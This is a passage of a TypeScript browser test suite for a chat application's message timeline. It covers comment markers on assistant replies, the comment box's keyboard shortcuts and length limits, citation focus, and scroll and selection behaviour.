      element.dispatchEvent(new PointerEvent("pointerdown", { bubbles: true, isPrimary: true }));
      window.getSelection()!.setBaseAndExtent(node, from, node, to);
      element.dispatchEvent(new MouseEvent("mouseup", { bubbles: true }));
    });
  }

  type CommentSelection = Parameters<NonNullable<TimelineProps["onCommentAssistantText"]>>[0];

  function CommentTimeline({
    entries,
    onSend,
    heldId,
  }: {
    entries: Entry[];
    onSend?: () => void;
    heldId?: string;
  }) {
    const [selection, setSelection] = useState<CommentSelection | null>(null);
    const [props] = useState(baseProps);
    return (
      <>
        <MessagesTimeline
          {...props}
          routeThreadKey={routeThreadKey}
          timelineEntries={entries}
          onCommentAssistantText={(next) => {
            setSelection(next);
            return true;
          }}
        />
        {selection && (
          <CommentBox
            threadKey={routeThreadKey}
            citation={selection.citation}
            sourceAnchor={selection.sourceAnchor}
            heldId={heldId}
            onClose={() => setSelection(null)}
            onSend={onSend}
          />
        )}
      </>
    );
  }

  function quote(text: string) {
    return {
      version: 1,
      environmentId: ENVIRONMENT_ID,
      threadId: ThreadId.make("thread-quote"),
      messageId: MessageId.make("reply"),
      text,
      start: 0,
      end: text.length,
      prefix: "",
      suffix: "",
    } as const;
  }

  function resetHeldComments() {
    useHeldCommentsStore.getState().clear(routeThreadKey);
    onTestFinished(() => useHeldCommentsStore.getState().clear(routeThreadKey));
  }

  describe("transcript comment markers", () => {
    const thread = { environmentId: ENVIRONMENT_ID, threadId: ThreadId.make("thread-quote") };
    const source = (text = "Alpha and Beta") =>
      v2Item("assistant_message", {
        id: "item-reply",
        messageId: "reply",
        runId: "run-source",
        text,
        streaming: false,
        updatedAt: DateTime.makeUnsafe(CREATED_AT),
      });
    const alpha = { ...quote("Alpha"), comment: "Check Alpha" };
    const beta = { ...quote("Beta"), start: 10, end: 14, comment: "Check Beta" };
    const links = `${serializeAssistantCitation(beta)}\n${serializeAssistantCitation(alpha)}`;
    const carrier = (text: string, status = "completed", id = "carrier") =>
      v2Item("user_message", {
        id: `item-${id}`,
        messageId: id,
        runId: `run-${id}`,
        text,
        status,
        inputIntent: "queued_turn",
        updatedAt: DateTime.makeUnsafe(CREATED_AT),
      });
    const reply = (streaming: boolean) =>
      v2Item("assistant_message", {
        id: "item-next",
        messageId: "next",
        runId: "run-next",
        text: "Follow-up",
        streaming,
        status: streaming ? "running" : "completed",
        updatedAt: DateTime.makeUnsafe("2026-03-17T19:14:28.000Z"),
      });

    function markerTimeline(items: ReadonlyArray<ReturnType<typeof v2Item>>) {
      resetHeldComments();
      const atom = Atom.make<ReadonlyArray<ReturnType<typeof v2Item>>>(items);
      const read = vi
        .spyOn(environmentThreadDetails, "timelineVisibleTurnItemsAtom")
        .mockImplementation((ref) => {
          expect(ref).toEqual(thread);
          return atom;
        });
      const registry = AtomRegistry.make();
      const props = baseProps();
      function Timeline({
        loading,
        optimisticMessages,
      }: {
        loading: boolean;
        optimisticMessages: NonNullable<TimelineProps["optimisticCommentMessages"]>;
      }) {
        const [edit, setEdit] = useState<CommentSelection>();
        return (
          <>
            <ThreadTimeline
              {...props}
              routeThreadKey={routeThreadKey}
              threadDetailRef={thread}
              entriesInput={{ optimisticMessages }}
              draftEntries={null}
              activeThreadKey={routeThreadKey}
              syncing={loading}
              detailLoading={loading}
              canOperateThread
              onCommentAssistantText={(selection) => {
                setEdit(selection);
                return true;
              }}
            />
            {edit ? (
              <CommentBox
                threadKey={routeThreadKey}
                citation={edit.citation}
                sourceAnchor={edit.sourceAnchor}
                heldId={edit.heldId}
                onClose={() => setEdit(undefined)}
              />
            ) : null}
          </>
        );
      }
      return {
        element: (
          loading = false,
          optimisticMessages: NonNullable<TimelineProps["optimisticCommentMessages"]> = [],
        ) => (
          <RegistryContext value={registry}>
            <Timeline loading={loading} optimisticMessages={optimisticMessages} />
          </RegistryContext>
        ),
        setItems: (next: ReadonlyArray<ReturnType<typeof v2Item>>) =>
          act(() => registry.set(atom, next)),
        [Symbol.dispose]: () => {
          read.mockRestore();
          registry.dispose();
        },
      };
    }

    function markers() {
      return [
        ...document.querySelectorAll<HTMLButtonElement>("[data-transcript-comment-marker]"),
      ].map((pip) => [
        pip.textContent,
        pip.dataset.transcriptCommentMarker,
        pip.getAttribute("aria-label"),
      ]);
    }

    it("uses tray order and opens the selected held comment for editing", async () => {
      using timeline = markerTimeline([source()]);
      const store = useHeldCommentsStore.getState();
      const id = store.add(routeThreadKey, alpha);
      store.add(routeThreadKey, beta);
      store.move(routeThreadKey, id, 1);
      await using _screen = await renderElement(timeline.element());
      await vi.waitFor(() =>
        expect(markers()).toEqual([
          ["1", "held", "Edit comment 1"],
          ["2", "held", "Edit comment 2"],
        ]),
      );
      await userEvent.click(page.getByRole("button", { name: "Edit comment 2" }));
      await expect
        .element(page.getByRole("dialog", { name: "Edit comment" }).getByRole("textbox"))
        .toHaveValue("Check Alpha");
    });

    it("restarts numbering in each sent message and only answers after a finished reply", async () => {
      using timeline = markerTimeline([
        source(),
        carrier(links),
        carrier(serializeAssistantCitation(alpha), "completed", "other"),
        reply(true),
      ]);
      await using _screen = await renderElement(timeline.element());
      await vi.waitFor(() =>
        expect(markers()).toEqual([
          ["1", "sent", "Go to comment 1"],
          ["2", "sent", "Go to comment 2"],
          ["1", "sent", "Go to comment 1"],
        ]),
      );
      await userEvent.click(page.getByRole("button", { name: "Go to comment 2" }));
      await vi.waitFor(() =>
        expect(document.activeElement?.getAttribute("data-assistant-citation-source")).toBe(
          "reply",
        ),
      );
      await timeline.setItems([
        source(),
        carrier(links),
        carrier(serializeAssistantCitation(alpha), "completed", "other"),
        reply(false),
      ]);
      await vi.waitFor(() =>
        expect(markers()).toEqual([
          ["1", "answered", "Go to comment 1"],
          ["2", "answered", "Go to comment 2"],
          ["1", "answered", "Go to comment 1"],
        ]),
      );
    });

    it("keeps queued comments held until their message enters the transcript", async () => {
      using timeline = markerTimeline([source(), carrier(links, "pending"), reply(false)]);
      await using _screen = await renderElement(timeline.element());
      await vi.waitFor(() =>
        expect(markers()).toEqual([
          ["1", "held", "Go to comment 1"],
          ["2", "held", "Go to comment 2"],
        ]),
      );
      await timeline.setItems([source(), reply(false), carrier(links)]);
      await vi.waitFor(() =>
        expect(markers()).toEqual([
          ["1", "sent", "Go to comment 1"],
          ["2", "sent", "Go to comment 2"],
        ]),
      );
    });

    it("reuses the editable pip while an optimistic send is pending and preserves it if delivery fails", async () => {
      using timeline = markerTimeline([source()]);
      const id = useHeldCommentsStore.getState().add(routeThreadKey, beta);
      const pending = {
        id: MessageId.make("pending-carrier"),
        role: "user" as const,
        runId: null,
        text: links,
        streaming: false,
        createdAt: CREATED_AT,
        updatedAt: CREATED_AT,
      };
      await using screen = await renderElement(timeline.element(false, [pending]));
      await vi.waitFor(() =>
        expect(markers()).toEqual([
          ["1", "held", "Edit comment 1"],
          ["2", "held", "Go to comment 2"],
        ]),
      );
      await screen.rerender(timeline.element());
      await vi.waitFor(() => expect(markers()).toEqual([["1", "held", "Edit comment 1"]]));
      expect(useHeldCommentsStore.getState().byThread[routeThreadKey]).toEqual([
        { id, citation: beta },
      ]);
    });

    it("withholds markers during loading and drops a lost passage without removing the tray item", async () => {
      using timeline = markerTimeline([source(), carrier(serializeAssistantCitation(beta))]);
      const id = useHeldCommentsStore.getState().add(routeThreadKey, alpha);
      await using screen = await renderElement(timeline.element(true));
      await expect.element(page.getByText("Alpha and Beta", { exact: true })).toBeVisible();
      expect(markers()).toEqual([]);
      await screen.rerender(timeline.element());
      await vi.waitFor(() =>
        expect(markers()).toEqual([
          ["1", "held", "Edit comment 1"],
          ["1", "sent", "Go to comment 1"],
        ]),
      );
      const passage = document.querySelector('[data-assistant-citation-source="reply"] p')!;
      await act(() => {
        passage.textContent = "Beta";
      });
      await vi.waitFor(() => expect(markers()).toEqual([["1", "sent", "Go to comment 1"]]));
      expect(useHeldCommentsStore.getState().byThread[routeThreadKey]).toEqual([
        { id, citation: alpha },
      ]);
    });

    it("has neither markers nor comment highlights for a plain conversation", async () => {
      using timeline = markerTimeline([
        source(),
        carrier(
          `Plain message\n[Assistant quote](t3-citation://v1/malformed)\n${serializeAssistantCitation(quote("Alpha"))}`,
        ),
        reply(false),
      ]);
      await using _screen = await renderElement(timeline.element());
      await expect.element(page.getByText("Alpha and Beta", { exact: true })).toBeVisible();
      expect(markers()).toEqual([]);
      expect(
        [...CSS.highlights.keys()].filter((name) => name.startsWith("t3-assistant-citation")),
      ).toEqual([]);
    });

    it("shows the comment and state on focus and on passage hover", async () => {
      using timeline = markerTimeline([
        source("Alpha"),
        carrier(serializeAssistantCitation(alpha)),
      ]);
      await using _screen = await renderElement(timeline.element());
      const pip = page.getByRole("button", { name: "Go to comment 1" });
      await expect.element(pip).toBeVisible();
      await act(() => (pip.element() as HTMLButtonElement).focus());
      const tooltip = page.getByRole("tooltip");
      await vi.waitFor(() =>
        expect(tooltip.query()?.textContent).toMatch(/^Check AlphaSent \d{1,2}:12/),
      );
      await act(() => (pip.element() as HTMLButtonElement).blur());
      await expect.element(tooltip).not.toBeInTheDocument();
      const passage = document.querySelector('[data-assistant-citation-source="reply"] p')!;
      const range = document.createRange();
      range.selectNodeContents(passage);
      const rect = range.getBoundingClientRect();
      await act(() =>
        passage.dispatchEvent(
          new PointerEvent("pointermove", {
            bubbles: true,
            pointerType: "mouse",
            clientX: rect.left + rect.width / 2,
            clientY: rect.top + rect.height / 2,
          }),
        ),
      );
      await vi.waitFor(() =>
        expect(tooltip.query()?.textContent).toMatch(/^Check AlphaSent \d{1,2}:12/),
      );
      await timeline.setItems([
        source("Alpha"),
        carrier(serializeAssistantCitation(alpha)),
        reply(false),
      ]);
      await vi.waitFor(() =>
        expect(tooltip.query()?.textContent).toMatch(/^Check AlphaAnswered \d{1,2}:14/),
      );
    });
  });

  it("offers Comment with a C hint and no Cite for text sent with send_to_user", async () => {
    const text = "The draft the next question refers to";
    await using _screen = await renderTimeline([sentEntry(text)], {
      onCommentAssistantText: () => {
        throw Error("selection must not open the box");
      },
    });
    await selectText(text);
    await expect.element(commentButton()).toBeEnabled();
    expect(commentButton().element().querySelector("kbd")?.textContent).toBe("C");
    expect(toolbar().element().querySelectorAll("button")).toHaveLength(1);
    expect(page.getByRole("button", { name: /cite/i }).query()).toBeNull();
  });

  it("opens the comment box with C and adds the full passage and multiline comment once", async () => {
    resetHeldComments();
    const text = "Answer 0 for thread-quote.";
    await using _screen = await renderElement(
      <CommentTimeline entries={[message(text, { role: "assistant" }, "reply")]} />,
    );
    await selectText(text);
    await expect.element(commentButton()).toBeEnabled();
    expect(toolbar().element().querySelectorAll("button")).toHaveLength(1);
    expect(page.getByRole("button", { name: /cite/i }).query()).toBeNull();
    const passage = page.getByText(text, { exact: true }).element().getBoundingClientRect();
    await userEvent.keyboard("c");
    await expect.element(commentInput()).toHaveFocus();
    const dialog = page.getByRole("dialog", { name: "New comment" });
    await expect.element(dialog).toHaveStyle({ width: "360px" });
    expect(dialog.element().getBoundingClientRect().top).toBeGreaterThanOrEqual(passage.bottom);
    await expect.element(page.getByPlaceholder("Comment on this passage")).toHaveFocus();
    const hint = page.getByText("Enter add · Shift Enter new line · Esc cancel", { exact: true });
    await expect.element(hint).toBeVisible();
    expect(Array.from(hint.element().querySelectorAll("kbd"), (key) => key.textContent)).toEqual([
      "Enter",
      "Shift",
      "Enter",
      "Esc",
    ]);
    expect(useHeldCommentsStore.getState().byThread).toEqual({});
    await userEvent.keyboard("Check this line.{Shift>}{Enter}{/Shift}Then rerun.{Enter}{Enter}");
    await expect.element(dialog).not.toBeInTheDocument();
    expect(useHeldCommentsStore.getState().byThread).toEqual({
      [routeThreadKey]: [
        {
          id: expect.any(String),
          citation: { ...quote(text), comment: "Check this line.\nThen rerun." },
        },
      ],
    });
  });

  it("opens a partial passage on unmodified C with Caps Lock on", async () => {
    resetHeldComments();
    const text = "First answer. Second example.";
    await using _screen = await renderElement(
      <CommentTimeline entries={[message(text, { role: "assistant" }, "reply")]} />,
    );
    await selectText(text, 6, 12);
    await expect.element(commentButton()).toBeEnabled();
    await act(() => {
      document.body.dispatchEvent(
        new KeyboardEvent("keydown", {
          key: "C",
          modifierCapsLock: true,
          bubbles: true,
          cancelable: true,
        }),
      );
    });
    await expect.element(commentInput()).toHaveFocus();
    await userEvent.keyboard("Keep this.{Enter}");
    await expect.element(commentInput()).not.toBeInTheDocument();
    expect(useHeldCommentsStore.getState().byThread).toEqual({
      [routeThreadKey]: [
        {
          id: expect.any(String),
          citation: {
            ...quote("answer"),
            start: 6,
            end: 12,
            prefix: "First ",
            suffix: ". Second example.",
            comment: "Keep this.",
          },
        },
      ],
    });
  });

  it.each([
    ["Agree", "Agree. "],
    ["Disagree", "Disagree: "],
    ["Why?", "Why? "],
    ["Change this", "Change this: "],
  ])("inserts the %s starter and hides the starter group", async (label, value) => {
    resetHeldComments();
    const text = "Answer for starters.";
    await using _screen = await renderElement(
      <CommentTimeline entries={[message(text, { role: "assistant" }, "reply")]} />,
    );
    await selectText(text);
    await userEvent.click(commentButton());
    await expect.element(page.getByRole("button", { name: "Add", exact: true })).toBeDisabled();
    await userEvent.keyboard("{Enter}");
    await expect.element(commentInput()).toHaveFocus();
    expect(useHeldCommentsStore.getState().byThread).toEqual({});
    await userEvent.click(page.getByRole("button", { name: label, exact: true }));
    await expect.element(commentInput()).toHaveValue(value);
    await expect.element(commentInput()).toHaveFocus();
    expect(page.getByRole("group", { name: "Quick starters" }).query()).toBeNull();
  });

  it.each(["Control", "Meta"])("adds before calling send on %s+Enter", async (modifier) => {
    resetHeldComments();
    const text = "Answer for send.";
    const onSend = vi.fn(() => {
      expect(useHeldCommentsStore.getState().byThread).toEqual({
        [routeThreadKey]: [
          { id: expect.any(String), citation: { ...quote(text), comment: "Send this." } },
        ],
      });
    });
    await using _screen = await renderElement(
      <CommentTimeline entries={[message(text, { role: "assistant" }, "reply")]} onSend={onSend} />,
    );
    await selectText(text);
    await userEvent.click(commentButton());
    await expect.element(commentInput()).toHaveFocus();
    await userEvent.keyboard(`Send this.{${modifier}>}{Enter}{/${modifier}}`);
    await expect.element(commentInput()).not.toBeInTheDocument();
    expect(onSend).toHaveBeenCalledExactlyOnceWith();
  });

  it("rejects blank and overlength comments and accepts the exact comment limit", async () => {
    resetHeldComments();
    const text = "Answer for limits.";
    await using _screen = await renderElement(
      <CommentTimeline entries={[message(text, { role: "assistant" }, "reply")]} />,
    );
    await selectText(text);
    await userEvent.click(commentButton());
    await expect.element(commentInput()).toHaveFocus();
    await commentInput().fill("   ");
    await userEvent.keyboard("{Enter}");
    expect(useHeldCommentsStore.getState().byThread).toEqual({});
    await commentInput().fill("x".repeat(8_001));
    await userEvent.keyboard("{Enter}");
    await expect
      .element(page.getByText("Comments can contain up to 8,000 characters.", { exact: true }))
      .toBeVisible();
    expect(useHeldCommentsStore.getState().byThread).toEqual({});
    await commentInput().fill("x".repeat(8_000));
    await userEvent.keyboard("{Enter}");
    await expect.element(commentInput()).not.toBeInTheDocument();
    expect(useHeldCommentsStore.getState().byThread).toEqual({
      [routeThreadKey]: [
        { id: expect.any(String), citation: { ...quote(text), comment: "x".repeat(8_000) } },
      ],
    });
  });

  it("arms Escape, resets after typing, and discards only after the next consecutive Escape", async () => {
    resetHeldComments();
    const text = "Answer for discard.";
    await using _screen = await renderElement(
      <CommentTimeline entries={[message(text, { role: "assistant" }, "reply")]} />,
    );
    await selectText(text);
    await userEvent.click(commentButton());
    await expect.element(commentInput()).toHaveFocus();
    await userEvent.keyboard("{Escape}");
    await expect.element(commentInput()).not.toBeInTheDocument();

    await selectText(text);
    await userEvent.click(commentButton());
    await expect.element(commentInput()).toHaveFocus();
    const hint = page.getByRole("status").getByText("Esc again to discard this comment");
    await userEvent.keyboard("draft{Escape}");
    await expect.element(hint).toBeVisible();
    await expect.element(commentInput()).toHaveValue("draft");
    await expect.element(commentInput()).toHaveFocus();
    await act(() => {
      commentInput()
        .element()
        .dispatchEvent(
          new KeyboardEvent("keydown", {
            key: "Escape",
            repeat: true,
            bubbles: true,
            cancelable: true,
          }),
        );
    });
    await expect.element(hint).toBeVisible();
    await expect.element(commentInput()).toHaveValue("draft");
    await userEvent.keyboard("!");
    await expect.element(hint).not.toBeInTheDocument();
    await userEvent.keyboard("{Escape}");
    await expect.element(hint).toBeVisible();
    await expect.element(commentInput()).toHaveValue("draft!");
    await userEvent.keyboard("{Escape}");
    await expect.element(commentInput()).not.toBeInTheDocument();
    expect(useHeldCommentsStore.getState().byThread).toEqual({});
  });

  it("updates and removes a held comment without appending a second item", async () => {
    resetHeldComments();
    const text = "Answer to edit.";
    const id = useHeldCommentsStore
      .getState()
      .add(routeThreadKey, { ...quote(text), comment: "Old" });
    await using _screen = await renderElement(
      <CommentTimeline entries={[message(text, { role: "assistant" }, "reply")]} heldId={id} />,
    );
    await selectText(text);
    await userEvent.click(commentButton());
    await expect.element(commentInput()).toHaveValue("Old");
    const field = commentInput().element() as HTMLTextAreaElement;
    expect([field.selectionStart, field.selectionEnd]).toEqual([3, 3]);
    await expect
      .element(page.getByText("Enter save · Shift Enter new line · Esc cancel"))
      .toBeVisible();
    await commentInput().fill("New");
    await userEvent.keyboard("{Enter}");
    await expect.element(commentInput()).not.toBeInTheDocument();
    expect(useHeldCommentsStore.getState().byThread).toEqual({
      [routeThreadKey]: [{ id, citation: { ...quote(text), comment: "New" } }],
    });
    await selectText(text);
    await userEvent.click(commentButton());
    await userEvent.click(page.getByRole("button", { name: "Remove", exact: true }));
    await expect.element(commentInput()).not.toBeInTheDocument();
    expect(useHeldCommentsStore.getState().byThread).toEqual({});
  });

  it("preserves the selection when the comment handler refuses it", async () => {
    const text = "Answer 1 for thread-quote.";
    const onComment = vi.fn((selection: CommentSelection) => {
      expect(selection.citation).toEqual(quote(text));
      expect(selection.sourceAnchor.range.toString()).toBe(text);
      expect(selection.sourceAnchor.source.dataset.assistantCitationSource).toBe("reply");
      return false;
    });
    await using _screen = await renderTimeline([message(text, { role: "assistant" }, "reply")], {
      routeThreadKey,
      onCommentAssistantText: onComment,
    });
    await selectText(text);
    await userEvent.click(commentButton());
    expect(onComment).toHaveBeenCalledTimes(1);
    await expect.element(toolbar()).toBeVisible();
    expect(window.getSelection()?.toString()).toBe(text);
  });

  it("keeps Comment enabled at the cap and explains the first character over it", async () => {
    const text = "x".repeat(8_001);
    expect(ASSISTANT_CITATION_MAX_TEXT_LENGTH).toBe(8_000);
    await using _screen = await renderTimeline([message(text, { role: "assistant" }, "reply")], {
      onCommentAssistantText: () => {
        throw Error("overlength selections must be refused");
      },
    });
    await selectText(text, 0, 8_000);
    await expect.element(commentButton()).toBeEnabled();
    await selectText(text);
    await expect.element(commentButton()).toBeDisabled();
    await userEvent.tab();
    await expect.element(page.getByRole("tooltip", { includeHidden: true })).toBeVisible();
    await expect
      .element(page.getByRole("tooltip", { includeHidden: true }))
      .toHaveTextContent("Select up to 8,000 characters to comment.");
    await userEvent.keyboard("c");
    await expect.element(toolbar()).toBeVisible();
    expect(window.getSelection()?.toString()).toBe(text);
  });

  it("explains a selection across two replies and refuses the shortcut", async () => {
    const first = "First quoted reply.";
    const last = "Second quoted reply.";
    await using screen = await renderTimeline(
      [
        message(first, { role: "assistant" }, "first"),
        message(last, { role: "assistant" }, "last"),
      ],
      {
        onCommentAssistantText: () => {
          throw Error("cross-reply selections must be refused");
        },
      },
    );
    await expect.element(screen.getByText(last)).toHaveStyle({ pointerEvents: "auto" });
    const start = screen.getByText(first).element().firstChild!;
    const end = screen.getByText(last).element().firstChild!;
    await act(() => window.getSelection()!.setBaseAndExtent(end, last.length, start, 0));
    await expect.element(toolbar()).toHaveTextContent("Select within one reply to comment");
    expect(toolbar().element().querySelectorAll("button:enabled")).toHaveLength(0);
    await userEvent.keyboard("c");
    await expect.element(toolbar()).toHaveTextContent("Select within one reply to comment");
  });

  it("hides for a collapsed selection and only takes plain C outside editing targets", async () => {
    const text = "Answer for keys.";
    await using _screen = await renderTimeline([message(text, { role: "assistant" }, "reply")], {
      onCommentAssistantText: () => {
        throw Error("shortcut must ignore this event");
      },
    });
    await selectText(text);
    await expect.element(commentButton()).toBeEnabled();
    for (const options of [
      { shiftKey: true },
      { ctrlKey: true },
      { metaKey: true },
      { altKey: true },
      { isComposing: true },
      { repeat: true },
    ]) {
      const event = new KeyboardEvent("keydown", {
        key: "c",
        bubbles: true,
        cancelable: true,
        ...options,
      });
      document.body.dispatchEvent(event);
      expect(event.defaultPrevented).toBe(false);
    }
    for (const tag of ["input", "textarea", "div"]) {
      const field = document.createElement(tag);
      if (tag === "div") field.contentEditable = "true";
      document.body.append(field);
      const event = new KeyboardEvent("keydown", { key: "c", bubbles: true, cancelable: true });
      field.dispatchEvent(event);
      field.remove();
      expect(event.defaultPrevented).toBe(false);
    }
    await selectText(text, 0, 0);
    await expect.element(toolbar()).not.toBeInTheDocument();
  });

  it("tabs to Comment first, then Ask in side chat, and dismisses on Escape", async () => {
    const text = "Answer 4 for thread-quote.";
    const ask = vi.fn<NonNullable<TimelineProps["onAskAssistantTextInSideChat"]>>((citation) => {
      expect(citation).toEqual(quote(text));
      return true;
    });
    await using _screen = await renderTimeline([message(text, { role: "assistant" }, "reply")], {
      routeThreadKey,
      onCommentAssistantText: () => {
        throw Error("Tab must not open the box");
      },
      onAskAssistantTextInSideChat: ask,
    });
    await selectText(text);
    await expect.element(toolbar()).toBeVisible();
    await userEvent.tab();
    await expect.element(commentButton()).toHaveFocus();
    const sideChat = page.getByRole("button", { name: "Ask in side chat" });
    await userEvent.tab();
    await expect.element(sideChat).toHaveFocus();
    await userEvent.keyboard("{Escape}");
    await expect.element(toolbar()).not.toBeInTheDocument();
    await selectText(text);
    await userEvent.click(sideChat);
    expect(ask).toHaveBeenCalledTimes(1);
  });

  it("moves focus to the cited response so screen readers follow it", async () => {
    await using _screen = await renderTimeline(
      [
        message("A question", {}, "question"),
        message("the cited answer", { role: "assistant" }, "cited"),
      ],
      { citationRequest: CITATION_REQUEST, citationHistory: { _tag: "found" } },
    );
    await vi.waitFor(() => {
      const cited = document.querySelector("[data-citation-highlighted]");
      expect(cited?.textContent).toContain("the cited answer");
      expect(cited?.contains(document.activeElement)).toBe(true);
    });
  });

  function CitationFollowTimeline({
    entries,
    routeThreadKey,
    citationRequest,
  }: {
    entries: Entry[];
    routeThreadKey: string;
    citationRequest: NonNullable<TimelineProps["citationRequest"]> | null;
  }) {
    const [staticProps] = useState(baseProps);
    const listRef = useRef<LegendListRef | null>(null);
    const [, setTimelineAnchor] = useState<{
      readonly threadKey: string | null;
      readonly messageId: MessageId | null;
    }>({ threadKey: routeThreadKey, messageId: null });
    const follow = useTimelineFollow({
      legendListRef: listRef,
      composerTimelineInset: 0,
      routeThreadKey,
      activeThreadKey: routeThreadKey,
      isServerThread: false,
      detailLoaded: false,
      conversationRows: [],
      workRows: [],
      threadStatus: "live",
      activeActivityRun: null,
      activeRunningTurnId: null,
      timelineEntries: entries,
      timelineAnchorMessageId: null,
      setTimelineAnchor,
    });
    return (
      <div className="relative flex h-80 w-[640px] flex-col">
        <MessagesTimeline
          {...staticProps}
          listRef={listRef}
          routeThreadKey={routeThreadKey}
          displayThreadKey={routeThreadKey}
          timelineEntries={entries}
          citationRequest={citationRequest}
          citationHistory={{ _tag: "found" }}
          liveFollowEnabled={follow.timelineLiveFollowEnabled}
          onIsAtEndChange={follow.onIsAtEndChangeStable}
          onViewportAttach={follow.attachTimelineViewport}
        />
        {follow.showScrollToBottom ? (
          <ScrollToEndButton
            summary={null}
            bottom={4}
            onScrollToEnd={() => follow.scrollToEnd(true)}
          />
        ) : null}
      </div>
    );
  }

  it("releases follow when a diagonal wheel over the minimap scrolls the timeline up", async () => {
    setup();
    const routeThreadKey = `environment-local:thread-wheel-${Math.random().toString(36).slice(2)}`;
    const entries = Array.from({ length: 16 }, (_, index) => [
      message(`Question ${index}`, {}, `user-${index}`),
      message(`Answer ${index}`, { role: "assistant" }, `assistant-${index}`),
    ]).flat();
    await using screen = await renderElement(
      <CitationFollowTimeline
        entries={entries}
        routeThreadKey={routeThreadKey}
        citationRequest={null}
      />,
    );
    const viewport = screen.container.querySelector<HTMLElement>(".messages-timeline-scroll")!;
    await vi.waitFor(() => expect(viewport.scrollTop).toBeGreaterThan(0));
    const start = viewport.scrollTop;
    const reached: WheelEvent[] = [];
    const record = (event: WheelEvent) => reached.push(event);
    viewport.addEventListener("wheel", record);
    using _listener = { [Symbol.dispose]: () => viewport.removeEventListener("wheel", record) };

    await userEvent.wheel(screen.button(/^Jump to message/), { delta: { x: 180, y: -100 } });

    await vi.waitFor(() => expect(viewport.scrollTop).toBeLessThan(start));
    expect(
      reached.map((event) => [
        event.isTrusted,
        event.target instanceof Element &&
          event.target.closest('[data-testid="timeline-minimap"]') !== null,
        event.defaultPrevented,
      ]),
    ).toEqual([[true, true, false]]);
    await expect.element(screen.getByRole("button", { name: "Scroll to end" })).toBeVisible();
  });

  it("shows Scroll to end when opening a remembered scrolled-up thread", async () => {
    setup();
    const routeThreadKey = `environment-local:thread-remount-${Math.random().toString(36).slice(2)}`;
    const entries = Array.from({ length: 16 }, (_, index) => [
      message(`Question ${index}`, {}, `remount-user-${index}`),
      message(`Answer ${index}`, { role: "assistant" }, `remount-assistant-${index}`),
    ]).flat();
    rememberTimelinePosition(
      routeThreadKey,
      { rowId: "entry-remount-user-4", offsetWithinRow: 0, scrollOffset: 0, atEnd: false },
      false,
    );
    await using screen = await renderElement(
      <CitationFollowTimeline
        entries={entries}
        routeThreadKey={routeThreadKey}
        citationRequest={null}
      />,
    );
    const viewport = screen.container.querySelector<HTMLElement>(".messages-timeline-scroll")!;
    await vi.waitFor(() => {
      const row = screen.container.querySelector('[data-timeline-row-id="entry-remount-user-4"]');
      expect(row).not.toBeNull();
      expect(
        Math.abs(row!.getBoundingClientRect().top - viewport.getBoundingClientRect().top),
      ).toBeLessThanOrEqual(2);
      expect(screen.button("Next turn")).not.toBeDisabled();
    });
    await expect.element(screen.getByRole("button", { name: "Scroll to end" })).toBeVisible();

    viewport.scrollTop = viewport.scrollHeight;
    await expect
      .element(screen.getByRole("button", { name: "Scroll to end" }))
      .not.toBeInTheDocument();
  });

  it("shows Scroll to end after a text selection drag scrolls the timeline up", async () => {
    setup();
    const routeThreadKey = `environment-local:thread-select-${Math.random().toString(36).slice(2)}`;
    const entries = Array.from({ length: 16 }, (_, index) => [
      message(`Question ${index}`, {}, `select-user-${index}`),
      message(`Answer ${index} `.repeat(40), { role: "assistant" }, `select-assistant-${index}`),
    ]).flat();
    await using screen = await renderElement(
      <CitationFollowTimeline
        entries={entries}
        routeThreadKey={routeThreadKey}
        citationRequest={null}
      />,
    );
    const viewport = screen.container.querySelector<HTMLElement>(".messages-timeline-scroll")!;
    const distanceFromEnd = () =>
      viewport.scrollHeight - viewport.scrollTop - viewport.clientHeight;
    await vi.waitFor(() => {
      expect(viewport.scrollHeight).toBeGreaterThan(viewport.clientHeight * 3);
      expect(distanceFromEnd()).toBeLessThanOrEqual(2);
    });
    const lastAnswer = screen.container.querySelector<HTMLElement>(
      '[data-timeline-row-id="entry-select-assistant-15"]',
    )!;
    const answerBox = lastAnswer.getBoundingClientRect();
    const box = viewport.getBoundingClientRect();
    const x = Math.round(answerBox.left + 60);
    const startY = Math.round(Math.min(answerBox.bottom, box.bottom) - 30);
    const mouse = (
      type: "mousePressed" | "mouseMoved" | "mouseReleased",
      y: number,
      buttons: number,
    ) =>
      cdp().send("Input.dispatchMouseEvent", {
        type,
        x,
        y,
        button: "left",
        buttons,
        clickCount: 1,
      });
    await mouse("mousePressed", startY, 1);
    await mouse("mouseMoved", startY - 20, 1);
    // Holding the drag above the viewport makes the browser scroll the selection into history.
    let step = 0;
    await vi.waitFor(
      async () => {
        step += 1;
        await mouse("mouseMoved", Math.max(1, Math.round(box.top) - 30 - (step % 2)), 1);
        expect(distanceFromEnd()).toBeGreaterThan(viewport.clientHeight * 2);
      },
      { timeout: 5_000, interval: 50 },
    );
    await mouse("mouseReleased", Math.max(1, Math.round(box.top) - 30), 0);
    expect(distanceFromEnd()).toBeGreaterThan(viewport.clientHeight);
    expect(String(getSelection()).length).toBeGreaterThan(0);

    await expect.element(screen.getByRole("button", { name: "Scroll to end" })).toBeVisible();
  });

  it("keeps a selection's start when Shift-click extends it across unmounted rows", async () => {
    setup();
    const routeThreadKey = `environment-local:thread-extend-${Math.random().toString(36).slice(2)}`;
    const entries = Array.from({ length: 80 }, (_, index) => [
      message(`Question ${index}`, {}, `extend-user-${index}`),
      message(`Marker[${index}] reply`, { role: "assistant" }, `extend-assistant-${index}`),
    ]).flat();
    await using screen = await renderElement(
      <CitationFollowTimeline
        entries={entries}
        routeThreadKey={routeThreadKey}
        citationRequest={null}
      />,
    );
    const viewport = screen.container.querySelector<HTMLElement>(".messages-timeline-scroll")!;
    const reply = (index: number) =>
      screen.container.querySelector<HTMLElement>(
        `[data-timeline-row-id="entry-extend-assistant-${index}"] p`,
      );
    await vi.waitFor(() => expect(reply(79)).not.toBeNull());
    const start = reply(79)!.firstChild!;
    const selection = getSelection()!;
    selection.setBaseAndExtent(start, 12, start, 4);

    await userEvent.wheel(viewport, { delta: { y: -20_000 } });
    await vi.waitFor(() => {
      expect(viewport.scrollTop).toBe(0);
      expect(reply(1)).not.toBeNull();
      expect(reply(40)).toBeNull();
    });
    await userEvent.click(reply(1)!, { modifiers: ["Shift"], position: { x: 20, y: 8 } });

    await vi.waitFor(() => expect(reply(40)).not.toBeNull());
    expect(selection.anchorNode).toBe(start);
    expect(selection.anchorOffset).toBe(12);
    expect(reply(1)!.contains(selection.focusNode)).toBe(true);
    for (const index of [2, 40, 78]) expect(String(selection)).toContain(`Marker[${index}]`);
  });
});

